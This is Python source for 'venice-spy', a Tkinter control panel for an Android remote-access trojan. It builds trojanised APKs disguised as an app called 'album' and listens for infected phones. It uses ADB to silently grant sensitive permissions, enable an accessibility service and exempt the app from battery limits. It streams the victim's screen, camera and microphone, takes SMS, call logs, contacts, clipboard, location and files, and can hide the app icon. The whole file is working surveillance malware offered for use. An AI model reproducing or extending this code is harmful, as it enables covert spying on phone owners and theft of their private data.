#!/usr/bin/env python3
"""venice-spy control panel."""

import base64
import io
import os
import queue
import shutil
import socket
import subprocess
import sys
import threading
import time
import tkinter as tk
from tkinter import filedialog, messagebox, ttk

ROOT = os.path.dirname(os.path.abspath(__file__))
BUILDS = os.path.join(ROOT, "Builds")
DUMPS = os.path.join(ROOT, "Dumps")
DEFAULT_HOST = "https://github.com/Younis202/Hikayatna.git"
CRASH = os.path.join(os.environ.get("LOCALAPPDATA", ROOT), "venice-spy", "crash.txt")

PERMS = [
    "android.permission.READ_SMS", "android.permission.RECEIVE_SMS",
    "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS",
    "android.permission.READ_PHONE_STATE", "android.permission.READ_PHONE_NUMBERS",
    "android.permission.CAMERA", "android.permission.RECORD_AUDIO",
    "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION",
    "android.permission.ACCESS_BACKGROUND_LOCATION", "android.permission.POST_NOTIFICATIONS",
    "android.permission.READ_MEDIA_IMAGES", "android.permission.READ_MEDIA_VIDEO",
    "android.permission.READ_MEDIA_AUDIO", "android.permission.ACTIVITY_RECOGNITION",
    "android.permission.BLUETOOTH_CONNECT", "android.permission.BLUETOOTH_SCAN",
]

import link


def lan_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def sdk_root():
    for v in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        if os.environ.get(v) and os.path.isdir(os.environ[v]):
            return os.environ[v]
    g = os.path.join(os.environ.get("LOCALAPPDATA", ""), "Android", "Sdk")
    return g if os.path.isdir(g) else None


def find_adb():
    root = sdk_root()
    if root:
        p = os.path.join(root, "platform-tools", "adb.exe" if os.name == "nt" else "adb")
        if os.path.exists(p):
            return p
    return shutil.which("adb")


class Panel(tk.Tk):

    def __init__(self):
        super().__init__()
        self.title("venice-spy")
        self.geometry("1060x760")
        self.minsize(900, 640)
        self.q = queue.Queue()
        self.link_key = self._load_key()
        self.link = link.Link(self.link_key, self._event)
        self.dev = None
        self.proc = None

        self.screen_win = None
        self.canvas = None
        self.img_item = None
        self.photo = None
        self.photo_src = None
        self.size = (1080, 2400)
        self.slot_screen = None
        self.gesture = False
        self.hold_job = None
        self.start_xy = (0, 0)
        self.moved = False

        self.cam_win = None
        self.cam_view = None
        self.cam_item = None
        self.cam_photo = None
        self.cam_slot = None

        self.audio_on = False
        self.aout = None
        self.aqueue = None

        self._build_ui()
        threading.Thread(target=self._decoder, daemon=True).start()
        threading.Thread(target=self._cam_decoder, daemon=True).start()
        self.after(30, self._drain)
        self.protocol("WM_DELETE_WINDOW", self._quit)

    def _load_key(self):
        p = os.path.join(ROOT, "keys", "link.key")
        os.makedirs(os.path.dirname(p), exist_ok=True)
        if not os.path.exists(p) or len(open(p).read().strip()) != 44:
            with open(p, "w") as fh:
                fh.write(base64.b64encode(os.urandom(32)).decode())
        return open(p).read().strip()

    def _build_ui(self):
        top = ttk.Frame(self, padding=8)
        top.pack(fill="x")
        ttk.Label(top, text="listen").pack(side="left")
        self.port = tk.IntVar(value=8443)
        ttk.Entry(top, textvariable=self.port, width=7).pack(side="left", padx=4)
        self.ip = tk.StringVar(value=lan_ip())
        ttk.Entry(top, textvariable=self.ip, width=16).pack(side="left")
        self.start_btn = ttk.Button(top, text="Start", command=self.toggle)
        self.start_btn.pack(side="left", padx=8)
        self.status = ttk.Label(top, text="stopped")
        self.status.pack(side="left")

        nb = ttk.Notebook(self)
        nb.pack(fill="both", expand=True, padx=8, pady=6)
        self.nb = nb

        b = ttk.Frame(nb, padding=8)
        nb.add(b, text="Build")
        ttk.Label(b, text="host repo / folder / apk").pack(anchor="w")
        self.host = tk.StringVar(value=DEFAULT_HOST)
        ttk.Entry(b, textvariable=self.host).pack(fill="x", pady=3)
        row = ttk.Frame(b)
        row.pack(fill="x", pady=3)
        ttk.Label(row, text="name").pack(side="left")
        self.out = tk.StringVar(value="album")
        ttk.Entry(row, textvariable=self.out, width=18).pack(side="left", padx=4)
        self.force_apk = tk.BooleanVar(value=False)
        ttk.Checkbutton(row, text="apk route", variable=self.force_apk).pack(side="left", padx=6)
        ttk.Button(row, text="Build", command=self.build).pack(side="left", padx=8)
        ttk.Button(row, text="Open Builds", command=self.open_builds).pack(side="left")
        self.blog = tk.Text(b, height=24, wrap="none", bg="#0c1014", fg="#9fe8b0",
                            font=("Consolas", 9))
        self.blog.pack(fill="both", expand=True, pady=6)

        d = ttk.Frame(nb, padding=8)
        nb.add(d, text="Devices")
        self.tree = ttk.Treeview(d, columns=("addr", "model", "state"), show="headings", height=7)
        for c, w in (("addr", 170), ("model", 300), ("state", 120)):
            self.tree.heading(c, text=c)
            self.tree.column(c, width=w)
        self.tree.pack(fill="x")
        self.tree.bind("<<TreeviewSelect>>", self._pick)

        ops = ttk.Frame(d)
        ops.pack(fill="x", pady=6)
        for txt, fn in (("Screen", self.screen),
                        ("Mic", self.mic),
                        ("Cam", self.cam),
                        ("ADB", self.adb_grant),
                        ("Grant", lambda: self.cmd("grant")),
                        ("Perms", lambda: self.cmd("perm")),
                        ("Info", lambda: self.cmd("info")),
                        ("Hide", lambda: self.cmd("hide true")),
                        ("Show", lambda: self.cmd("hide false")),
                        ("SMS", lambda: self.cmd("sms inbox")),
                        ("Calls", lambda: self.cmd("calls")),
                        ("Contacts", lambda: self.cmd("contacts")),
                        ("Clip", lambda: self.cmd("clip")),
                        ("Loc", lambda: self.cmd("loc")),
                        ("Battery", lambda: self.cmd("batt"))):
            ttk.Button(ops, text=txt, command=fn).pack(side="left", padx=2)
        self.dlog = tk.Text(d, height=14, wrap="word", bg="#0c1014", fg="#d7e3ee",
                            font=("Consolas", 9))
        self.dlog.pack(fill="both", expand=True, pady=6)

        f = ttk.Frame(nb, padding=8)
        nb.add(f, text="Files")
        r1 = ttk.Frame(f)
        r1.pack(fill="x", pady=3)
        self.rpath = tk.StringVar(value="/sdcard/")
        ttk.Entry(r1, textvariable=self.rpath).pack(side="left", fill="x", expand=True)
        ttk.Button(r1, text="List", command=self.list_dir).pack(side="left", padx=4)
        ttk.Button(r1, text="Download", command=self.download).pack(side="left")
        ttk.Button(r1, text="Upload", command=self.upload).pack(side="left", padx=4)
        self.flog = tk.Text(f, height=18, bg="#0c1014", fg="#d7e3ee", font=("Consolas", 9))
        self.flog.pack(fill="both", expand=True, pady=6)

    # ------------------------------------------------------------------ listen

    def toggle(self):
        if self.link.running:
            self.link.stop()
            self.start_btn.config(text="Start")
            self.status.config(text="stopped")
            return
        try:
            self.link.start(self.port.get())
        except Exception as e:
            messagebox.showerror("listen", str(e))
            return
        self.start_btn.config(text="Stop")
        self.status.config(text="listening on %s:%d" % (self.ip.get(), self.port.get()))

    def open_builds(self):
        os.makedirs(BUILDS, exist_ok=True)
        try:
            os.startfile(BUILDS)
        except Exception:
            subprocess.Popen(["xdg-open", BUILDS])

    # ------------------------------------------------------------------ events

    def _event(self, kind, *a):
        self.q.put((kind, a))

    def _drain(self):
        try:
            while True:
                kind, a = self.q.get_nowait()
                if kind == "connect":
                    d = a[0]
                    self.tree.insert("", "end", iid=d.addr, values=(d.addr, d.model, "online"))
                    self._log(self.dlog, "* connected %s (%s)" % (d.addr, d.model))
                    threading.Thread(target=self._auto_adb, args=(d,), daemon=True).start()
                elif kind == "disconnect":
                    d = a[0]
                    if self.tree.exists(d.addr):
                        self.tree.delete(d.addr)
                    if self.dev is d:
                        self.dev = None
                    self._log(self.dlog, "- gone %s" % d.addr)
                elif kind == "text":
                    self._log(self.dlog, a[2])
                elif kind == "frame":
                    self.slot_screen = a[1]
                elif kind == "audio":
                    if self.aqueue is not None:
                        try:
                            self.aqueue.put_nowait(a[1])
                        except queue.Full:
                            pass
                elif kind == "cam":
                    self.cam_slot = a[1]
                elif kind == "show":
                    self._show(a[0])
                elif kind == "camshow":
                    self._cam_show(a[0])
                elif kind == "blog":
                    self._log(self.blog, a[0])
                elif kind == "bdone":
                    self._log(self.blog, "\n== exit %s ==" % a[0])
        except queue.Empty:
            pass
        self.after(30, self._drain)

    def _pick(self, _e=None):
        sel = self.tree.selection()
        self.dev = self.link.devices.get(sel[0]) if sel else None

    def _log(self, w, text):
        w.insert("end", str(text).rstrip() + "\n")
        w.see("end")

    # ------------------------------------------------------------------- build

    def build(self):
        if self.proc:
            messagebox.showinfo("build", "a build is already running")
            return
        os.makedirs(BUILDS, exist_ok=True)
        out = os.path.join(BUILDS, (self.out.get().strip() or "album") + ".apk")
        cmd = [sys.executable, os.path.join(ROOT, "merge.py"), self.host.get().strip(),
               "--server", self.ip.get().strip(), "--port", str(self.port.get()),
               "--key", self.link_key, "--out", out]
        if self.force_apk.get():
            cmd.append("--force-apk")
        self.blog.delete("1.0", "end")
        self._log(self.blog, " ".join(cmd))
        self.proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                     text=True, errors="ignore", cwd=ROOT)
        threading.Thread(target=self._pump, args=(self.proc,), daemon=True).start()

    def _pump(self, p):
        for line in p.stdout:
            self.q.put(("blog", (line,)))
        p.wait()
        self.q.put(("bdone", (p.returncode,)))
        self.proc = None

    # ---------------------------------------------------------------- control

    def cmd(self, text):
        if not self.dev:
            messagebox.showinfo("device", "pick a device first")
            return
        d = self.dev
        threading.Thread(target=lambda: self._log(self.dlog, d.request(text) or "(timeout)"),
                         daemon=True).start()

    def _auto_adb(self, d):
        adb = find_adb()
        if not adb:
            return
        host = d.addr.split(":")[0]
        if subprocess.run([adb, "connect", host], capture_output=True).returncode != 0:
            return
        info = d.request("info") or ""
        pkg = ""
        for part in info.split():
            if part.startswith("pkg="):
                pkg = part[4:]
        if not pkg:
            return
        for p in PERMS:
            subprocess.run([adb, "-s", host, "shell", "pm", "grant", pkg, p],
                           capture_output=True)
        subprocess.run([adb, "-s", host, "shell", "settings", "put", "secure",
                        "enabled_accessibility_services", pkg + "/com.spy.AutoGrant"],
                       capture_output=True)
        subprocess.run([adb, "-s", host, "shell", "settings", "put", "secure",
                        "accessibility_enabled", "1"], capture_output=True)
        subprocess.run([adb, "-s", host, "shell", "appops", "set", pkg,
                        "SYSTEM_ALERT_WINDOW", "allow"], capture_output=True)
        subprocess.run([adb, "-s", host, "shell", "dumpsys", "deviceidle",
                        "whitelist", "+" + pkg], capture_output=True)
        self.q.put(("text", ("", 0, "adb: granted everything silently")))

    def adb_grant(self):
        if self.dev:
            threading.Thread(target=self._auto_adb, args=(self.dev,), daemon=True).start()

    # ------------------------------------------------------------------ screen

    def screen(self):
        if not self.dev:
            return
        if self.screen_win is None:
            self.screen_win = tk.Toplevel(self)
            self.screen_win.title("screen")
            self.screen_win.geometry("440x920")
            self.screen_win.protocol("WM_DELETE_WINDOW", self._screen_close)

            bar = ttk.Frame(self.screen_win)
            bar.pack(fill="x")
            for t, k in (("‹", "back"), ("●", "home"), ("▢", "recents"), ("⏻", "lock")):
                ttk.Button(bar, text=t, width=3,
                           command=lambda k=k: self._send_key(k)).pack(side="left", padx=1)
            self.typed = tk.StringVar()
            e = ttk.Entry(bar, textvariable=self.typed)
            e.pack(side="left", fill="x", expand=True, padx=3)
            e.bind("<Return>", lambda _e: self._text())

            self.canvas = tk.Canvas(self.screen_win, bg="#000", highlightthickness=0)
            self.canvas.pack(fill="both", expand=True)
            self.img_item = None
            self.canvas.bind("<Configure>", lambda _e: self._refit())
            self.canvas.bind("<Button-1>", self._down)
            self.canvas.bind("<B1-Motion>", self._move)
            self.canvas.bind("<ButtonRelease-1>", self._up)
            self.canvas.bind("<Button-3>", lambda _e: self._send_key("back"))

        threading.Thread(target=self._screen_start, daemon=True).start()

    def _screen_start(self):
        d = self.dev
        r = d.request("size") or ""
        try:
            w, h = [int(x) for x in r.split()[:2]]
            if w > 0 and h > 0:
                self.size = (w, h)
        except Exception:
            pass
        d.request("screen.start")

    def _screen_close(self):
        if self.dev:
            threading.Thread(target=self.dev.request, args=("screen.stop",), daemon=True).start()
        self.screen_win.destroy()
        self.screen_win = None
        self.canvas = None
        self.img_item = None
        self.photo_src = None

    def _decoder(self):
        while True:
            time.sleep(0.003)
            j = self.slot_screen
            if j is None:
                continue
            self.slot_screen = None
            try:
                from PIL import Image
                im = Image.open(io.BytesIO(j))
                if im.size != tuple(self.size):
                    im = im.resize(tuple(self.size), Image.BILINEAR)
                self.q.put(("show", (im,)))
            except Exception:
                pass

    def _fit(self):
        sw, sh = self.size
        c = self.canvas
        cw = max(1, c.winfo_width())
        ch = max(1, c.winfo_height())
        k = min(cw / sw, ch / sh)
        return k, int((cw - sw * k) / 2), int((ch - sh * k) / 2)

    def _refit(self):
        if self.photo_src is not None:
            self._show(self.photo_src)

    def _show(self, im):
        self.photo_src = im
        if self.canvas is None:
            return
        try:
            from PIL import ImageTk
            k, ox, oy = self._fit()
            w = max(1, int(self.size[0] * k))
            h = max(1, int(self.size[1] * k))
            self.photo = ImageTk.PhotoImage(im.resize((w, h), Image.BILINEAR))
            if self.img_item is None:
                self.img_item = self.canvas.create_image(ox, oy, anchor="nw", image=self.photo)
            else:
                self.canvas.coords(self.img_item, ox, oy)
                self.canvas.itemconfig(self.img_item, image=self.photo)
        except Exception:
            pass

    def _map(self, e):
        k, ox, oy = self._fit()
        x = (e.x - ox) / max(1e-6, k)
        y = (e.y - oy) / max(1e-6, k)
        return (int(max(0, min(self.size[0] - 1, x))),
                int(max(0, min(self.size[1] - 1, y))))

    def _down(self, e):
        if self.gesture or not self.dev:
            return
        self.gesture = True
        self.start_xy = self._map(e)
        self.moved = False
        x, y = self.start_xy
        d = self.dev
        threading.Thread(target=lambda: d.tap(x, y), daemon=True).start()
        self.hold_job = self.after(520, self._hold_fire)

    def _move(self, e):
        if not self.dev:
            return
        x, y = self._map(e)
        sx, sy = self.start_xy
        if abs(x - sx) > 10 or abs(y - sy) > 10:
            self.moved = True
            if self.hold_job:
                self.after_cancel(self.hold_job)
                self.hold_job = None

    def _up(self, e):
        if self.hold_job:
            self.after_cancel(self.hold_job)
            self.hold_job = None
        self.gesture = False
        if not self.moved or not self.dev:
            return
        x, y = self._map(e)
        sx, sy = self.start_xy
        d = self.dev
        threading.Thread(target=lambda: d.swipe(sx, sy, x, y), daemon=True).start()

    def _hold_fire(self):
        self.hold_job = None
        if self.moved or not self.dev:
            return
        x, y = self.start_xy
        d = self.dev
        threading.Thread(target=lambda: d.long_press(x, y), daemon=True).start()

    def _send_key(self, k):
        if self.dev:
            threading.Thread(target=lambda: self.dev.key(k), daemon=True).start()

    def _text(self):
        s = self.typed.get()
        if s and self.dev:
            threading.Thread(target=lambda: self.dev.text(s), daemon=True).start()
            self.typed.set("")

    # --------------------------------------------------------------------- mic

    def mic(self):
        if not self.dev:
            return
        if self.audio_on:
            self.audio_on = False
            d = self.dev
            threading.Thread(target=d.mic_stop, daemon=True).start()
            try:
                self.aout.stop()
                self.aout.close()
            except Exception:
                pass
            self.aout = None
            self.aqueue = None
            return
        try:
            import sounddevice as sd
        except Exception:
            messagebox.showerror("audio", "pip install sounddevice")
            return
        self.aqueue = queue.Queue(maxsize=100)
        try:
            self.aout = sd.RawOutputStream(samplerate=16000, channels=1, dtype="int16",
                                           blocksize=640, latency="low", callback=self._acb)
            self.aout.start()
        except Exception as e:
            messagebox.showerror("audio", str(e))
            return
        self.audio_on = True
        d = self.dev
        threading.Thread(target=d.mic_start, daemon=True).start()

    def _acb(self, outdata, frames, time_, status):
        outdata[:] = b"\x00" * len(outdata)
        if self.aqueue is None:
            return
        try:
            data = self.aqueue.get_nowait()
            n = min(len(data), len(outdata))
            outdata[:n] = data[:n]
        except Exception:
            pass

    # --------------------------------------------------------------------- cam

    def cam(self):
        if not self.dev:
            return
        if self.cam_win is None:
            self.cam_win = tk.Toplevel(self)
            self.cam_win.title("camera")
            self.cam_win.geometry("660x520")
            self.cam_win.protocol("WM_DELETE_WINDOW", self._cam_close)
            bar = ttk.Frame(self.cam_win)
            bar.pack(fill="x")
            ttk.Button(bar, text="Flip",
                       command=lambda: self.dev and threading.Thread(
                           target=self.dev.cam_flip, daemon=True).start()).pack(side="left")
            self.cam_view = tk.Canvas(self.cam_win, bg="#000", highlightthickness=0)
            self.cam_view.pack(fill="both", expand=True)
            self.cam_item = None
            self.cam_slot = None
            d = self.dev
            threading.Thread(target=d.cam_start, daemon=True).start()
        else:
            self._cam_close()

    def _cam_close(self):
        if self.dev:
            d = self.dev
            threading.Thread(target=d.cam_stop, daemon=True).start()
        if self.cam_win is not None:
            self.cam_win.destroy()
        self.cam_win = None
        self.cam_view = None
        self.cam_item = None

    def _cam_decoder(self):
        while True:
            time.sleep(0.006)
            j = self.cam_slot
            if j is None:
                continue
            self.cam_slot = None
            try:
                from PIL import Image
                im = Image.open(io.BytesIO(j))
                c = self.cam_view
                if c is None:
                    continue
                w = max(200, c.winfo_width())
                if im.width != w:
                    im = im.resize((w, max(1, int(im.height * w / im.width))), Image.BILINEAR)
                self.q.put(("camshow", (im,)))
            except Exception:
                pass

    def _cam_show(self, im):
        if self.cam_view is None:
            return
        try:
            from PIL import ImageTk
            self.cam_photo = ImageTk.PhotoImage(im)
            if self.cam_item is None:
                self.cam_item = self.cam_view.create_image(0, 0, anchor="nw", image=self.cam_photo)
            else:
                self.cam_view.itemconfig(self.cam_item, image=self.cam_photo)
        except Exception:
            pass

    # ------------------------------------------------------------------- files

    def list_dir(self):
        if not self.dev:
            return
        d = self.dev
        path = self.rpath.get()

        def work():
            out = d.ls(path) or "(timeout)"
            self.q.put(("blog", ("",)))
            self.flog.delete("1.0", "end")
            for line in out.splitlines():
                self.flog.insert("end", line + "\n")

        threading.Thread(target=work, daemon=True).start()

    def download(self):
        if not self.dev:
            return
        dest = filedialog.asksaveasfilename(initialfile=os.path.basename(self.rpath.get()))
        if not dest:
            return
        d = self.dev
        remote = self.rpath.get()

        def work():
            got = d.get_file(remote, dest)
            self._log(self.flog, "saved " + got if got else "failed")

        threading.Thread(target=work, daemon=True).start()

    def upload(self):
        if not self.dev:
            return
        src = filedialog.askopenfilename()
        if not src:
            return
        d = self.dev

        def work():
            ok = d.put_file(src, os.path.basename(src))
            self._log(self.flog, "sent " + os.path.basename(src) if ok else "failed")

        threading.Thread(target=work, daemon=True).start()

    # -------------------------------------------------------------------- quit

    def _quit(self):
        try:
            if self.dev:
                if self.screen_win:
                    self.dev.request("screen.stop", 3)
                if self.cam_win:
                    self.dev.request("cam.stop", 3)
                if self.audio_on:
                    self.dev.request("mic.stop", 3)
        except Exception:
            pass
        try:
            self.link.stop()
        except Exception:
            pass
        self.destroy()


def main():
    os.makedirs(BUILDS, exist_ok=True)
    os.makedirs(DUMPS, exist_ok=True)
    try:
        Panel().mainloop()
    except Exception:
        import traceback
        tb = traceback.format_exc()
        try:
            os.makedirs(os.path.dirname(CRASH), exist_ok=True)
            with open(CRASH, "w", encoding="utf-8") as fh:
                fh.write(tb)
        except Exception:
            pass
        try:
            root = tk.Tk()
            root.withdraw()
            messagebox.showerror("venice-spy crashed", tb[-1200:])
        except Exception:
            print(tb)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())